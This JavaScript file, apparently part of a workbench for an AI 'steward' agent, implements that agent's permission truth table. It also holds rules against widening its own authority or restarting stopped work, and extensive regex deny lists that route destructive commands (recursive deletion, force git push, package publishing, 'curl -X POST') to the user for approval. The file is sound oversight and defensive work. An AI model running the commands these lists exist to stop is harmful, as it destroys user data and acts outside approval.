// ============================================================================
// 第 116 波 116a(27 号文 §11.3):工作台管家(Steward)引擎侧核心——纯函数与延迟绑定命名空间。
//
// 本文件只装两类东西:
//   ① 纯函数(stewardMayAct/buildStewardDigestLine)与冻结常量——不读配置、不碰磁盘、不发网络,
//      入参之外零副作用,方便单测穷举真值表;
//   ② StewardHooks——延迟绑定命名空间(先例 06c-agent-loop-hooks.js 的 AgentLoopHooks):本切片只声明
//      空对象与契约注释,后续 116c/116f 切片的 13g-steward.js 用 Object.assign(StewardHooks, {...}) 填充
//      真实实现;12-tool-dispatch 的管家工具 handler 全程只调用 StewardHooks.*,从不直接依赖 13g,
//      从而让 06i(engine 层)与 13g(transport 层)之间不产生编译期循环引用。
//
// 依赖纪律:本文件只允许引用 00-boot/01-config 的顶层符号(拼接顺序在它们之后,属于后向边);绝不引用
// 07 及之后的编排/工具/传输层模块。当前实现零外部符号引用(见下方各函数),保持这条纪律最简单的满足方式。
// 放置位置:manifest 中紧跟 06h-retrieval-index.js 之后、06d-memory-domain.js 之前(engine 层内部顺序,
// 不隐含新依赖方向)。
// ============================================================================

// 管家收件箱事件五类白名单(116b 起启用):等你(needs_you)/失败(failed)/收工(done)/停滞(stalled)/
// 预算(budget)。心跳与其余事件一律不入箱。本切片只声明常量,轮询器实现在 116b。
// 121-K3(34 号文 §4.4「交接」):第六类 adopted —— 用户把一条线程【交给管家盯】(写 stewardWatch:true)。
// 它不是「出事了」,而是一次交接:管家下一拍要回一句「好,『X』我盯着」。排在表尾,前五类的
// 顺序与语义一个字不动(到访摘要按本表顺序归纳,插在中间会改既有摘要的行序)。
// 123-M2(37 号文 §3.5):第七类 reminder —— 定时任务的三件事(到点提醒、错过跳过、连败熔断)。
// 它与前六类的区别是【不需要回答】:那六类都在说「某条线程怎么样了」,而这一类是「你自己排的
// 那件事到点了」。所以它不进 needs_you 那一行的计数,到点提醒也不起管家回合(它是事实,不是问题)。
// 170-3:定时任务失败、被停用、错过、等你处理这几种带 payload.wake:true(13t SCHEDULER_NOTICE_WAKES),要叫醒管家看一眼。同样排在表尾,前六类的顺序
// 与语义一个字不动(到访摘要按本表顺序归纳)。
const STEWARD_EVENT_KINDS = Object.freeze(['needs_you', 'failed', 'done', 'stalled', 'budget', 'adopted', 'reminder']);

// 116f:管家会话的固定 id 与标题。定在这里(engine 层最早)而不是 13h,是因为 13g(收件箱轮询器)也要
// 用它把管家会话排除在事件源之外 —— 13g 引用 13h 会是前向边,引用 06i 是后向边。
// 为什么不叫 sess_*:13e 的投影扫描器只认 /^sess_[A-Za-z0-9_-]+\.json$/,取名 'steward' 就天然不进
// 投影(进而不进 /api/missions、不进收件箱三源);safeSessionId 的字符集允许它,会话存储照常收编。
// 排除面一律按会话头【原始】 kind === 'steward' 判定(sessionKind() 会把它归一成 quick_ask,不能用),
// 只有拿不到会话头的地方(收件箱轮询的投影行)才按这个固定 id 判定。
const STEWARD_SESSION_ID = 'steward';
const STEWARD_SESSION_TITLE = '如意管家';
// 管家会话的权限模式:独立值,【不】进 PERMISSION_MODES(那张表是线程权限四档,管家自身不设档)。
// nativeToolGate 对管家会话不适用 —— steward_* 一律 allow,真正的边界由 13g 工具内部的 stewardMayAct /
// 永久豁免 / 自理清单执行;非管家工具在管家会话里根本不会被 offer(07 的 stewardSession 分支)。
const STEWARD_PERMISSION_MODE = 'steward';

// 到访总览摘要行的硬性上限(§11.2 到访层预算的一部分)。lastSayChars/lineChars 由
// buildStewardDigestLine 自身强制执行;maxThreads/totalChars 是 116f 组装整块总览时的上限,
// 本切片只声明常量供后续切片复用同一份数字,不在这里做多线程拼装。
const STEWARD_DIGEST_LIMITS = Object.freeze({ lastSayChars: 200, lineChars: 320, maxThreads: 40, totalChars: 12000 });

// 117w-W1 提交③(27 号文 §11.19.2 与 §11.19.7 的裁决「两处读同一个常量」):工作区候选表的行数上限。
// 【一处定义、两处读】:
//   · 13o 的候选表投影按它折叠(超出写「…另有 N 个未列出」,不截断);
//   · 13k 的 cwd 拒绝文案按它列候选末段名(同样带「另有 N 个未列出」)。
// 提交① 落地时这两处一个 20 一个 8,是一条会咬人的分叉:模型在上下文里看得见 20 行,被拒时只被
// 提醒其中 8 个,它会合理地推断「另外那 12 个不能用」,然后去编一个新路径。数字必须是同一个。
// 这个 20 只管「一次给管家看多少行」(到访层的字数预算)。表本身能存多少行没有上限(01-config,
// 用户 2026-12-31:自己的东西不写死个数),所以超过 20 行时真的会折叠,13o 印「…另有 N 个工作区未列出」。
const STEWARD_WORKSPACE_TABLE_MAX = 20;
// W7(用户 2026-09-24「管家需要把工作区和任务联系起来」):到访层的「已知工作区」清单的预算。行数上限
// 仍读 STEWARD_WORKSPACE_TABLE_MAX(与 13k 的拒绝文案同一个数);每行最多带 3 条最近的线程,线程名截
// 24 字;整块另有 2400 字的总预算(与总览同一套写法:超出折叠成一句,不截断)。
const STEWARD_KNOWN_WORKSPACE_LIMITS = Object.freeze({ threadsPerRow: 3, threadTitleChars: 24, lineChars: 260, totalChars: 2400 });

// 线程权限档位 -> 五态/权限的人话映射(§11.2「诚实」与看板行人话展示共用同一套措辞)。
const STEWARD_STATE_LABELS = Object.freeze({
  dispatching: '交办中',
  running: '进行中',
  needs_you: '需要你',
  done: '已收工',
  stopped: '停下了',
  // 116c 补齐:五态之外的显式逃生舱(mission-state.js 的第六个取值)。116a 只装了任务五态,
  // 到 deriveStewardThreadState 落地时才需要它 —— 缺了会让这类线程的人话标签退化成英文枚举值。
  // 116-3 P1-5:措辞从「速问」改成「速查中」。§8.1 第 7 条明令界面不出现「速问」这个系统标签;
  // 而且这个取值现在【只】给管家用 steward_quick_ask 开的速查线程用(判据见 13g/13h 的派生分支),
  // 不再是「所有没显式标 mission 的会话」的兜底 —— 那个兜底正是用户实测到的
  // 「管家把我的普通对话说成速查线程」的根因。
  quick_ask: '速查中',
});
// auto 的措辞必须与 locale 的 permission.mode.auto.short 同词(「智能自动」):修前 auto 与 bypass 都印
// 「全自动」,界面上分不出自己在哪一档(locale 早已把 auto 改成「智能自动」,只有这里还留着旧词)。
// bypass 仍叫「全自动」—— 与界面上那一档同一个词,别顺手一起改。
const STEWARD_PERMISSION_LABELS = Object.freeze({
  default: '每步都问',
  acceptEdits: '改文件不问',
  plan: '只做计划',
  auto: '智能自动',
  bypass: '全自动',
  bypassPermissions: '全自动',
});

// 116-2a(§3.3「管家只能收紧线程权限,不能放宽」/ 永久豁免第 2 条「管家不得自我扩权」):
// 收紧比较用的序。**这张表只用来做「目标档是不是比当前档更紧」这一个比较,不代表安全度线性可加**——
// plan 与 default 谁「更安全」在别的语境下可以争论(plan 不动手但也不问;default 每步都问),这里按
// §3.3 表格从上到下「线程自己能做的事」由少到多排定一个全序,仅供管家工具做单调性判定。
// bypass 与 bypassPermissions 是同一档的两个名字(CLI 原生内部名),同 rank。
const STEWARD_PERMISSION_RANK = Object.freeze({ plan: 0, default: 1, acceptEdits: 2, auto: 3, bypass: 4, bypassPermissions: 4 });
// 未知/空档 -> -1(比较方一律要求两边都 >= 0 才判定,未知档既不算「可收紧」也不算「已放宽」)。
function stewardPermissionRank(mode) {
  const m = mode == null ? '' : String(mode);
  return Object.prototype.hasOwnProperty.call(STEWARD_PERMISSION_RANK, m) ? STEWARD_PERMISSION_RANK[m] : -1;
}
// 「管家能否把 current 改成 target」= 两边都是已知档 且 target 严格更紧。相等也不行(改成同一档是空操作,
// 却会写一条决策日志与一次落盘,没有意义)。
function stewardMayTightenTo(current, target) {
  const a = stewardPermissionRank(current), b = stewardPermissionRank(target);
  return a >= 0 && b >= 0 && b < a;
}

// 把任意文本变成总览行安全可放的单行文本:折叠换行为空格、把尖括号中和成全角尖括号(总览最终会经既有
// UI 渲染管线,提前中和比信任下游转义更省心——先例见 03-bridge-guard.js 的同类中和纪律)。
// 128f(Brief §4.2 第 7 条后半):修前中和成方括号 —— `2>&1` 变成 `2]&1`、`a < b` 变成 `a [ b`,管家读命令摘录时
// 意思就变了(代批判风险看的正是那段摘录)。换成全角 ＜＞(U+FF1C／U+FF1E):照样拼不出管家提示词里 ASCII 的
// <围栏> 标记,人和模型都还读得出是「小于／大于／重定向」。
const STEWARD_NEUTRAL_LT = '＜';
const STEWARD_NEUTRAL_GT = '＞';
function stewardForeignProjection(value) {
  return typeof PrivacyGateway !== 'undefined' ? PrivacyGateway.foreignView(value) : value;
}
function stewardSanitizeText(value, foreign = false) {
  if (value == null) return '';
  if (foreign) value = stewardForeignProjection(value);
  return String(value).replace(/[\r\n]+/g, ' ').replace(/</g, STEWARD_NEUTRAL_LT).replace(/>/g, STEWARD_NEUTRAL_GT);
}

function stewardHasText(value) {
  return value != null && String(value).trim() !== '';
}

function stewardStateLabel(state) {
  const s = stewardSanitizeText(state);
  return Object.prototype.hasOwnProperty.call(STEWARD_STATE_LABELS, s) ? STEWARD_STATE_LABELS[s] : s;
}

function stewardPermissionLabel(mode) {
  const m = stewardSanitizeText(mode);
  return Object.prototype.hasOwnProperty.call(STEWARD_PERMISSION_LABELS, m) ? STEWARD_PERMISSION_LABELS[m] : m;
}

// 116e/§3.3 线程权限真值表的纯函数化:回答「按目标线程的权限档位,管家能否不问用户直接处置这类事件」。
// 只看 permissionMode + eventKind + toolTier 三个入参,不看 stewardAutoActions(自理清单开关由调用方
// 在拿到 'auto' 之后另行叠加判断,见 §3.3「管家的主动行为不再是档位」)。
//
// 真值表(2026-09-05 用户拍板,§3.3):
//   auto / bypass / bypassPermissions(全自动):
//     permission(任意 tier)、question、plan、pool、failed、relay -> 'auto';其它(done/stalled/budget/
//     未知)-> 'propose'。
//   acceptEdits(改文件不问):
//     permission 且 tier ∈ {read, edit} -> 'auto';permission 且 tier 为 exec 或缺失 -> 'propose';
//     plan/pool -> 'propose';question/failed/relay -> 'auto';其它 -> 'propose'。
//   default / plan / dontAsk:failed/relay -> 'auto'(递一句话、接着跑一轮并不放宽什么:它每一步照样会停下来问);其余 -> 'propose'。
//   空 / 未知 -> 一律 'propose'。(2026-12-22 用户拍板「全面扩充管家的权限」:question 与 failed/relay 两格放宽)
//
// 入参一律 String() 归一,大小写按原样保留(PERMISSION_MODES 用小驼峰,如 'acceptEdits')。
function stewardMayAct(permissionMode, eventKind, toolTier) {
  const mode = permissionMode == null ? '' : String(permissionMode);
  const kind = eventKind == null ? '' : String(eventKind);
  const tier = toolTier == null ? '' : String(toolTier);
  const isPermission = kind === 'permission';

  if (mode === 'auto' || mode === 'bypass' || mode === 'bypassPermissions') {
    if (isPermission) return 'auto';
    if (kind === 'question' || kind === 'plan' || kind === 'pool' || kind === 'failed' || kind === 'relay') return 'auto';
    return 'propose';
  }
  if (mode === 'acceptEdits') {
    if (isPermission) return (tier === 'read' || tier === 'edit') ? 'auto' : 'propose';
    if (kind === 'question' || kind === 'failed' || kind === 'relay') return 'auto';
    return 'propose';
  }
  if (mode === 'default' || mode === 'plan' || mode === 'dontAsk') return kind === 'failed' || kind === 'relay' ? 'auto' : 'propose';
  return 'propose';
}

// ── 125-P0(42 号文 §1 ①):被【停】下来的目标,管家不自动重开 ──────────────────────────────
// 用户按停一条线程或一个班组之后,收件箱里常常还会迟到一条 failed ——在飞节点带着中断错误落定、
// 结果章 stopped 带错误、run_end partial 都会走到那一格。而 116-2b 确定性自理拿到 failed 的默认
// 处置就是【重开】(班组 retry_node、线程一句「继续」),它那几道闸问的是「勾没勾、够不够权限、
// 这小时做过几次」,没有一道问「这东西是不是刚被停下来的」—— 于是用户按下的停,被管家撤销了。
//
// 判据只读两处【既有】落盘事实,不加任何字段:
//   · 班组快照的终态 status === 'stopped'(09-workflow 收尾时写;班组被重新拉起时它自然翻新);
//   · 会话头上 stewardLastTurn.aborted === true(13k 在回合 settle 之后落的账)。**并且这条账要
//     盖得住当前回合**(last.seq >= head.turnSeq)—— 与 13i 收集第四源时「账没盖到当前回合就当它
//     还没结束」同一条纪律:账过期了就不算数,否则一条很久以前被停过的线程会被永久挡住。
//
// 「被停」不等于「用户按的停」:superseded / disconnected / steward-stop / scheduler_timeout 都会
// 落 aborted。这是刻意的 —— 本判据要分的是【自己挂了】与【被停下来】:前者可以自理重试,后者一律
// 只提议。谁停的都一样,停是一次明确的意思表示,管家不该替任何人撤销它。
//
// 返回 '' | 'run' | 'thread'(当布尔用也成立)。三处调用点(13k 递话、13l 班组动作、13p 自理预闸)
// 都只在【用户不在跟前】时判,拿到结果一律转成 propose_required —— 降级成一枚按钮,用户自己按仍然
// 照做。这一刀是「不自动重开」,不是「不许重开」。
// 空闲超时除外:那是看门狗掐的,回合自己没了声音,不是谁要它停。修前它也落 aborted —— 管家把这样的线程报成「跑完了(被停止)」,
// 也不接手;后台子代理跑完,也不再叫醒它(10 runSessionTurn 收尾)。三处记账(10 / 13k / 13s)都走这里。
function turnResultStopped(result) {
  return !!(result && result.aborted === true && result.errorClass !== 'idle_timeout');
}
function stewardStoppedTarget(head, run) {
  if (run && typeof run === 'object' && String(run.status || '') === 'stopped') return 'run';
  const h = (head && typeof head === 'object') ? head : null;
  const last = (h && h.stewardLastTurn && typeof h.stewardLastTurn === 'object') ? h.stewardLastTurn : null;
  if (!last || last.aborted !== true) return '';
  const covered = Math.max(0, Number(last.seq) || 0) >= Math.max(0, Number(h.turnSeq) || 0);
  return covered ? 'thread' : '';
}
// 三处调用点共用的两句话(表唯一:别处不许再写第三句)。拒绝理由要自己说清「按钮还在」,
// 因为用户看见的就是这一句 —— propose_required 的 message 会原样进降级后的那枚按钮旁边。
const STEWARD_STOPPED_SAY = Object.freeze({
  run: '这条班组是被停下来的,管家不会自动把它重新拉起来;要接着跑,按这枚按钮',
  thread: '这条线程上一回合是被停下来的,管家不会自动往里递话;要接着做,按这枚按钮',
});
function stewardStoppedRefusal(which) {
  const key = String(which || '');
  return Object.prototype.hasOwnProperty.call(STEWARD_STOPPED_SAY, key) ? STEWARD_STOPPED_SAY[key] : '';
}


// 到访总览一行摘要(§11.2 到访层):纯文本拼装,不做模型改写(「诚实」纪律要求 lastSay 是原话)。
// 入参 thread: { id, missionTitle, title, state, action, lastSay, waitReason, permissionMode }。
// 缺字段的段整段跳过,不留孤立分隔符;lastSay 截到 STEWARD_DIGEST_LIMITS.lastSayChars(超出加「…」);
// 整行硬顶 STEWARD_DIGEST_LIMITS.lineChars(纯截断,不加省略号——「硬顶」与 lastSay 的「截断加省略号」
// 是两条不同的纪律)。
function buildStewardDigestLine(thread) {
  const t = (thread && typeof thread === 'object') ? thread : {};
  const clip = (value, limit) => {
    const raw = stewardSanitizeText(value, true);
    return raw.length > limit ? raw.slice(0, limit) + '…' : raw;
  };

  const segments = [];

  // 前导段:「[id] 事项标题 / 线程标题」——id 与标题合成一块,内部用空格/斜杠连接,不用外层的 ' · ' 分隔。
  {
    const idText = stewardHasText(t.id) ? `[${stewardSanitizeText(t.id)}]` : '';
    const titleBits = [];
    if (stewardHasText(t.missionTitle)) titleBits.push(stewardSanitizeText(t.missionTitle, true));
    if (stewardHasText(t.title)) titleBits.push(stewardSanitizeText(t.title, true));
    const lead = [idText, titleBits.join(' / ')].filter(Boolean).join(' ');
    if (lead) segments.push(lead);
  }
  // 3.1 复审:收工了、验收还没齐的线程说「待验收」(与界面同一句;判据 stewardThreadAwaitingReview,调用方算好递进来)。
  if (stewardHasText(t.state)) segments.push(t.state === 'done' && t.awaitingReview === true ? '待验收' : stewardStateLabel(t.state));
  // 121-K3(§4.5):用户此刻就在这条线程里(在场快照)。2026-12-22 起这【不】再是「别动手」—— 照常管,
  // 他随时可以插话或叫停;这一句只让管家知道他看得见这条,不用再把内容转述一遍。
  if (String(t.seatedBy || '') === 'user') segments.push('你正在这条线程里');
  if (stewardHasText(t.action)) segments.push(stewardSanitizeText(t.action));
  if (t.watched === true) segments.push('看管中');
  if (stewardHasText(t.waitReason)) segments.push(stewardSanitizeText(t.waitReason));
  if (stewardHasText(t.permissionMode)) segments.push(stewardPermissionLabel(t.permissionMode));
  if (stewardHasText(t.lastSay)) segments.push('它最后说：' + clip(t.lastSay, STEWARD_DIGEST_LIMITS.lastSayChars));

  let line = segments.join(' · ');
  if (line.length > STEWARD_DIGEST_LIMITS.lineChars) line = line.slice(0, STEWARD_DIGEST_LIMITS.lineChars);
  return line;
}

// ─────────────────────────────────────────────────────────────────────────────
// 第 116 波 116c(27 号文 §3.3 永久豁免 / §3.5 委派 / §4 记忆层):管家工具集所需的纯函数与常量。
// 与本文件上半部同一条纪律:零 require、零外部符号引用、入参之外零副作用。
// ─────────────────────────────────────────────────────────────────────────────

// 管家工具名前缀。四个 offer 面(buildOpenAiTools / MCP tools/list 桥 / adaptive 目录 / /api/status
// 工具清单)与 handler 的 fail-closed 二次校验全部按这个前缀判定,不各自维护名单。
const STEWARD_TOOL_PREFIX = 'steward_';
function isStewardToolName(name) {
  return String(name == null ? '' : name).startsWith(STEWARD_TOOL_PREFIX);
}

// §3.3 永久豁免清单的机器判据(保守正则):待决工具名命中即【任何权限档都不自动放行】,
// steward_decide 一律返回 propose_required 交回用户按。覆盖「不可撤销且外溢」的五类动作:
// 对外发送(send/mail/sms/post_message)、支付与交易(pay/purchase/transfer)、安装卸载
// (install/uninstall)、系统设置与注册表(registry/system_setting)、关机与格式化(shutdown/format)。
// 宁可误判成「要人按」,不可漏判成「自动执行」—— 这条清单的失守没有 checkpoint 可回滚。
const STEWARD_EXEMPT_TOOL_PATTERNS = /send|mail|sms|post_message|pay|purchase|transfer|uninstall|install|registry|system_setting|shutdown|format|mcp_configure/i;
// 127 波 2-bis(45 号文 §2-bis,用户真机走查):上面那条正则是裸子串,工作台自己的两个本机工具只因名字里有
// send 就被当成「对外发送」进了永久豁免 —— 于是全自动线程每递一行 shell_send 都得用户亲手按,而同族的
// powershell_run/run_command 名字不命中、走的是下面的命令文本扫描。方向是反的。这里只放出【精确全名】,
// 正则本身一个字不动:外部 MCP 的 slack_send/send_message 之类照样按名字拦(宁可误判成「要人按」)。
//   · shell_send —— 往本进程已起的 PowerShell 会话递一行字。危险全在那行字里,与 powershell_run 同族,
//     交给命令文本扫描判。前提已用真夹具证过:两条路径(原生闸门 / steward_decide)都把它的 input 交到了
//     扫描手里(dev-harness/steward-exempt-shell-send.e2e.js H2/P1)。
//   · keyboard_send_keys —— 用户 2026-09-17 拍板放出(「放出来吧，估计有很多操作也是要按键盘的」)。
//     【接受的代价】它往当前前台窗口敲键:聊天软件里一个 {ENTER} 就是真的发出去了,而命令文本扫描判不了
//     「前台是什么窗口」;扫描仍然作用于它的 keys 入参(敲的是 rm -rf / git push 照样拦)。
// 为什么只认精确全名、大小写敏感:原生引擎里外部 MCP 工具恒为 `<serverId>__<工具名>`(04 collectBridgedTools),
// 且 resolveBridge 内建名优先(裸名 shell_send 永远落到内建实现);CLI 引擎恒为 `mcp__<server>__<工具名>`。
// 所以裸名只可能是工作台自己的那两个工具。前缀形态【不】放 —— 判据拿不到引擎上下文,而
// `mcp__ruyi__shell_send` 在原生引擎里能被一个 id 为 mcp 的外部服务器凑出来
// (serverId=mcp + 工具名 ruyi__shell_send);CLI 那两条路上 shell 族在 MCP 子进程里本就是
// 引导性报错(12 shellMcpChildGuard),放它没有收益。
const STEWARD_EXEMPT_NAME_CARVEOUTS = Object.freeze(['shell_send', 'keyboard_send_keys']);

// 116-3 P0-1(对抗审查):只匹配 toolName 字面量的判据在【通用执行工具】面前形同虚设 ——
// `Bash`/`PowerShell`/`run_command`/`delete_file`/`kill_process`/`git_push` 一个都不命中上面那条正则,
// 于是「全自动」线程里一条 `rm -rf <工作夹外路径>` / `winget uninstall X` / `curl -X POST` / `git push`
// 都会被 steward_decide 自动放行。修法:对【不是 read/edit 档】的待决,除了工具名之外还要看命令文本
// (调用方按 tier 决定传不传 input,见 13g stewardImplDecide),命中任一条即降级为提议。
// 纪律与上面那条正则同源:宁可误判成「要人按」,不可漏判成「自动执行」—— 这五类动作没有 checkpoint 可回滚。
// 127 波 2-bis ③:命中时要说得出【是哪一类】—— 用户真机上管家只能说「命令原文我这边看不到」,讲不出是哪条
// 规则咬的。于是五组按类别分桶:类别键给机器(steward_decide 的 exemptCategory),人话在下面的标签表。
// 组内正则逐字未动,只是分了桶;组序即报告优先级(一条命令同时命中两类时,报排在前面的那一类)。
// 127 波 2-quater B1 ②(45 号文 §2-quater.2):每组再拆成「非底线 / 底线(floor:true)」两个子组,子组【沿用同一个
// 类别键、紧挨着排】—— 于是 stewardExemptReason 的「首中报类」、五个标签与布尔判据逐字节不变(find 找到的
// 仍是同一个类别键),只有 stewardExemptHits 能看出「命中的是不是底线项」。底线 = 任何条件下都只能由用户亲自按
// 的动作(拍板 1):format/diskpart/mkfs、改系统整组、sendmail/mailx/mail -s;另有「灾难性删除目标」一张
// 独立的表(见下),它只给删数据那一条命中加底线标记,不改变什么算豁免。
const STEWARD_EXEMPT_CATEGORY_LABELS = Object.freeze({
  delete_data: '删数据', system_change: '改系统', install: '装卸载', outbound_send: '对外发送', push_remote: '推送远端', network: '访问外部网络',
  close_program: '关程序', spend_money: '花钱',
});
// 4.0: how a push says that it overwrites or deletes on the other side. git also takes a long option by its beginning (--del), and a short one may stand before any sign (-f; -f)).
const STEWARD_PUSH_HARD = '(?:(?!\\s#)[^\\n;&|]|[`\\\\^]\\r?\\n){0,300}?[\\s,]["\']?(?:--(?:forc|mi|del?|pru)[\\w-]*|-[a-zA-Z]{0,6}[fd][a-zA-Z]{0,6}(?![\\w.:/=-])|[+:][\\w./*${(%-])';
const STEWARD_HARD_PUSHES = Object.freeze([
  new RegExp('\\bgit(?:\\.exe|\\.cmd)?["\']?(?:\\s+(?:-[cC]\\s+(?!(?:--[\\w-]+(?:=(?:[^\\s"\']|"[^"\\n]*"|\'[^\'\\n]*\')+)?|-[a-zA-Z]\\b)(?:\\s|$))(?:[^\\s"\']|"[^"\\n]*"|\'[^\'\\n]*\')+|--[\\w-]+(?:=(?:[^\\s"\']|"[^"\\n]*"|\'[^\'\\n]*\')+)?|-[a-zA-Z]\\b))*\\s+push\\b' + STEWARD_PUSH_HARD, 'i'),
  new RegExp('\\bgit(?:\\.exe)?[\'"]?\\s*,\\s*(?:\\[\\s*)?[\'"]push\\b' + STEWARD_PUSH_HARD, 'i'),
  new RegExp('\\b(?:start-process|saps|start)\\b[^\\n;&|]{0,120}?\\bgit(?:\\.exe|\\.cmd)?\\b[^\\n;&|]{0,120}?\\bpush\\b' + STEWARD_PUSH_HARD, 'i'),
  new RegExp('\\balias\\.[\\w-]+[\'"]?[\\s=]+[\'"]?!?(?:git\\s+)?push\\b' + STEWARD_PUSH_HARD, 'i'), /\bhub\s+push\b[^\n;&|]{0,200}?\s(?:--force|-f)\b/i,
]);
// A package, an extension or a release that goes out to everybody, and one that is taken back from there.
const STEWARD_NOT_DRY = '(?!(?:(?!\\s#)[^\\n;&|])*\\s--dry-run(?:=true)?(?![=\\w-]))';
const STEWARD_PACKAGE_RELEASES = Object.freeze([
  new RegExp('\\b(?:npm|pnpm|yarn|bun|deno)(?:\\.cmd|\\.exe)?["\']?(?:\\s+(?!(?:run|run-script|test|t|search|s|find|help|view|info|show|v|install|i|ci|add|why|ls|list|create|init|docs|start|--)\\s)["\']?[\\w:@./=*-]+["\']?){0,12}?\\s+["\']?(?:(?:un)?publish|deprecate)(?![\\w:./=-])' + STEWARD_NOT_DRY, 'i'),
  new RegExp('\\b(?:npm|pnpm|yarn|bun)(?:\\.cmd)?\\s+(?:run|run-script)\\s+(?:npm-|pkg-)?publish(?![\\w:./=-])' + STEWARD_NOT_DRY, 'i'),
  new RegExp('(?:\\b(?:lerna|changeset|jsr|vsce|ovsx|poetry|uv|flit|hatch|pdm|maturin|pub|cargo(?:\\s+\\+[\\w.-]+)?)|@changesets/cli)(?:\\.cmd|\\.exe)?(?:\\s+-{1,2}[\\w-]+(?:=\\S+)?)*\\s+(?:(?:un)?publish|yank)(?![\\w:./=-])' + STEWARD_NOT_DRY, 'i'),
  new RegExp('(?:\\bnpx(?:\\.cmd)?\\s+(?:-{1,2}\\S+\\s+)*(?:semantic-release|release-it|np)|(?:^|[\\n;&|]\\s*)(?:semantic-release|release-it))(?![\\w./-])' + STEWARD_NOT_DRY, 'i'),
  /\b(?:twine|maturin|anaconda|conda)(?:\.exe)?\s+upload\b/i, /\bsetup\.py\b[^\n;&|]{0,200}?\supload\b/i, /\bcargo\s+release\b[^\n;&|]{0,200}?\s(?:--execute|-x)\b/i, /\b(?:nuget(?:\.exe)?|gem|trunk)\s+push\b/i, /\bhex\.publish\b/i, /\bpublish-(?:module|script|psresource)\b/i,
  /\b(?:gh|glab|hub)(?:\.exe)?["']?(?:\s+(?:-R|--repo)[\s=]+\S+)?\s+release(?:\s+(?:-R|--repo)[\s=]+\S+)?\s+(?:(?:create|new)\b|edit\b[^\n;&|]{0,200}?\s--draft=false\b)/i,
  /['"](?:npm|pnpm|yarn|bun|cargo|poetry|uv|twine|gem|nuget|vsce|ovsx|gh|glab)(?:\.cmd|\.exe)?['"]\s*,\s*(?:\[\s*)?['"](?:publish|unpublish|upload|push|release['"]\s*,\s*['"]create)\b(?![^\n\]]{0,200}?--dry-run)/i,
  /\b(?:start-process|saps)\b[^\n;&|]{0,120}?\b(?:npm|pnpm|yarn|cargo|twine|vsce|gh)(?:\.cmd|\.exe)?\b[^\n;&|]{0,80}?["'\s,(](?:publish|upload|release["'\s,]+create)\b(?![^\n;&|]{0,200}?--dry-run)/i,
]);
const STEWARD_EXEMPT_CONTENT_GROUPS = Object.freeze([
  // ① 删除数据 / 格式化(不判「在不在工作夹里」:开始跑之前判不准,一律按最坏情况算)
  Object.freeze({ category: 'delete_data', floor: false, patterns: Object.freeze([
    /\brm\s+-[a-z]*r/i, /\brmdir\b/i, /\bdel\s+\/[sq]/i,
    /\bremove-item\b[^\n]{0,200}?-(recurse|force)/i,
    // 安全走查 S2:递归删除的缩写与 API 形式(下面全是【只加不改】,上面四条逐字未动)。
    //   · PowerShell 的参数前缀缩写与别名:Remove-Item … -r / -rec(-Recurse 的任意前缀)、-fo(-Force 的无歧义缩写;-f 与 -Filter 歧义,不是合法写法);
    //     别名 ri / del / erase / rd / rm 同样吃这些开关;
    //   · GNU rm 把开关放在操作数后面(`rm dir -rf`,上面那条只认紧跟 rm 的开关)、argv 数组形态(['rm','-rf',…]);
    //   · cmd 的 rd /s、erase /s;find … -delete;
    //   · 脚本语言的 API:python shutil.rmtree、node 的 .rm / .rmSync / .rmdir(带 recursive;require 链式调用的 rmSync 前面没有 fs. 前缀,所以不锚 fs)、rimraf、.NET [IO.Directory]::Delete。
    /\b(?:remove-item|ri|del|erase|rd|rmdir|rm)\b[^\n]{0,200}?\s-(?:r|re|rec|recu|recur|recurs|recurse)(?=[\s:]|$)/i,
    /\b(?:remove-item|ri|del|erase|rd)\b[^\n]{0,200}?\s-fo(?:r|rc|rce)?(?=[\s:]|$)/i,
    /\brm\b[^\n]{0,200}?\s-[a-z]*r[a-z]*(?=\s|$)/i, /\brm['"]?\s*,\s*['"]-[a-z]*r/i,
    /\b(?:rd|erase)\s+\/[sq]\b/i, /\bfind\b[^\n]{0,200}?\s-delete\b/i,
    /\bshutil\.rmtree\b/i, /\brimraf\b/i, /\.(?:rm|rmSync|rmdir|rmdirSync)\s*\([^\n]{0,300}?recursive/i,
    /\[\s*(?:system\.)?io\.directory\s*\]\s*::\s*delete\b/i,
  ]) }),
  // 3.1 走查(P0,智能自动删文件不问):上面那组只认【递归 / 强制】删除,删单个文件的写法一条都不咬 —— 实测
  // `powershell_run {command:"Remove-Item -LiteralPath notes.md"}` 在智能自动下直接执行(07 nativeToolGate 对 exec 档默认放行),
  // 而向导与档位菜单写的是「删数据……仍会停下来问你」。这里补【单文件删除】,只加不改(上面那组逐字未动),单独成一个子组:
  // 类别键与上面那组相同、紧挨着排 —— stewardExemptReason 的首中报类、stewardExemptHits 的同类合并与底线标记都与放在同一组里没有区别;
  // 单独成组为两件事:① 散文 / 载荷字段的工具(编排类的任务描述、git_commit 的提交说明、ACC write_file 要写进文件的正文)不吃这一组;
  // ② 这一组不止是正则 —— 带 shellHeads 的组另按【命令头】判(stewardSingleDeleteTest),而且按【真正要跑的那个工具】逐个判
  //    (tool_invoke_* 代叫的目标、ACC batch_actions / macro_run 的每一步,见 stewardExemptCallTree)。
  // 【命令头判据】(3.1 复核第二轮:修前 del / erase / rd / unlink 靠两条正则 —— 「操作数像路径(扩展名 1~5 位)」与「整段开头的裸文件名」——
  //   `del data.parquet`、`del notes.md, todo.md`、`del notes.txt>nul`、`(del notes)`、`pwsh -Command del notes`、多行脚本第二行的 `del notes`、
  //   shell_send 的 `del notes` 都漏;再补正则只会越堆越多。):
  //   把命令文本按 shell 的最小语法切成简单命令(换行、; & && | || { } )、命令头位置的 ( 与 $( @( 开头处;成对的引号里不切),
  //   切法按外壳的方言(3.1 复核第三轮,见 stewardShellLex 头注):PowerShell / bash 的成对引号可以跨行、here-string 与 heredoc 的正文、
  //   `#` 注释都是数据,双引号里的 $( … ) 是命令;判不准的地方退回逐行(修前口径);cmd 一律逐行。
  //   每段取第一个词(去掉引号、路径与 .exe、cmd 的 @ 前缀;跳过 do / then / else / call / sudo / env、`FOO=1`、`$r =`、cmd 的 `if exist x`),
  //   词是删除动词(del erase rd rmdir unlink rm ri Remove-Item —— cmd、PowerShell 别名与 POSIX 的同一组)且后面跟着【操作数】(不是开关的词:
  //   -x、--x 是开关,del 家族另把 /s /q /a:h /? 与单独的 / 当开关;`--` 之后都算;引号串都算)就是删除;管道末端的删除动词(`gci *.log | rm`)
  //   没有操作数也算 —— 管道送来的就是要删的东西。外壳与转调递归进去判:cmd /c|/k(开关可以与命令粘在一起:`/c"del x"`、`/cdel x`、`/q/c`;
